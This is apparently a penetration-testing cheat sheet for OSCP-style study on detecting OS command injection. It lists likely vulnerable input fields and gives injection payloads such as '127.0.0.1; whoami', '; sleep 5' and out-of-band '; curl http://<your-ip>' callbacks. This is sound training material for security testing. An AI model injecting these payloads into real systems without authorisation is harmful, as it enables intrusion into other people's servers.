# ================================
# 1. WHERE TO DETECT (High-value targets)
# ================================

## High Probability Inputs (Test FIRST)

1. Network Tools
   - ping
   - traceroute
   - nslookup
   Example input:
   127.0.0.1

2. File Name Inputs
   - create file
   - export/download PDF
   - rename file

3. System Functionalities
   - backup system
   - log viewer
   - system status/info

4. Admin Panels
   - maintenance tools
   - automation scripts

5. File Upload (filename processing)


##  Medium Probability

- Search bars
- Filters
- URL parameters (?file=, ?host=)


## Low Probability (Avoid wasting time)

- Login forms → usually SQL Injection
- Comment sections → usually XSS
- Static forms (no backend processing)


# ================================
# 2. HOW TO DETECT (Step-by-step)
# ================================

##  Step 1: Basic Test

; whoami

Example:
127.0.0.1; whoami

 If system user appears → VULNERABLE


##  Step 2: System Info Check

; id
; uname -a

 If system information is returned → CONFIRMED


##  Step 3: Try Different Operators

;      → command separator
&&     → execute if previous succeeds
||     → execute if previous fails
|      → pipe output

Example:
127.0.0.1 && whoami


##  Step 4: Error-Based Detection

; invalidcommand

If error appears:
"command not found"

→ Command executed → VULNERABLE


##  Step 5: Time-Based (Blind Injection)

; sleep 5

If response is delayed → CONFIRMED


##  Step 6: Out-of-Band (Advanced)

; ping <your-ip>
; curl http://<your-ip>

 If request is received → CONFIRMED


# ================================
# 3. CONFIRMATION SIGNS
# ================================

- Extra command output appears (whoami, id)
- Response delay observed
- Error messages returned
- External network request received


# ================================
# 4. TESTING FLOW (IMPORTANT)
# ================================

1. Identify input field
2. Inject:
   ; whoami
3. If no output:
   ; sleep 5
4. If still nothing:
   ; ping <your-ip>
5. Confirm vulnerability


# ================================
# 5. REAL EXAMPLE
# ================================

Input Field:
Ping IP:

Payload:
127.0.0.1; whoami

Output:
Pinging 127.0.0.1
www-data

→ Command Injection Confirmed


# ================================
# 6. PRO TIPS (OSCP)
# ================================

- Understand application functionality first
- Do not blindly inject everywhere
- Focus on inputs interacting with system commands
- Always try multiple payload variations
